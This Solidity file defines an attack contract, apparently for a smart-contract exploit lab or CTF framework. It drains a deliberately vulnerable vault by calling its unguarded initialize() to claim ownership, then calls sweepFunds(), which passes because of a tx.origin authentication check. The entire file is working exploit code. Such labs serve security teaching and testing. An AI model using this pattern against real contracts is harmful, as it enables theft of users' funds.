// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import { AttackBase } from "../AttackBase.sol";

interface IVulnerableVault {
    function initialize(address _owner) external;
    function sweepFunds(address payable to) external;
}

/// @title AttackVault
/// @notice Exploits two vulnerabilities in VulnerableVault:
///   1. Missing initializer guard — reinitialize with our tx.origin as owner
///   2. tx.origin auth — sweepFunds() passes because tx.origin == our newly set owner
/// @dev The key insight: tx.origin is always the EOA executing the script.
///      We set that EOA as owner via initialize(), then sweepFunds() with
///      tx.origin check passes automatically. No need to trick anyone.
contract AttackVault is AttackBase {
    constructor(address attackRegistry) AttackBase(attackRegistry) {}

    /// @inheritdoc AttackBase
    function _attack(address target) internal override {
        // Vuln 1: reinitialize with tx.origin (our EOA) as owner
        IVulnerableVault(target).initialize(tx.origin);

        // Vuln 2: sweepFunds checks tx.origin == owner — passes since we just set it
        IVulnerableVault(target).sweepFunds(payable(address(this)));
    }
}
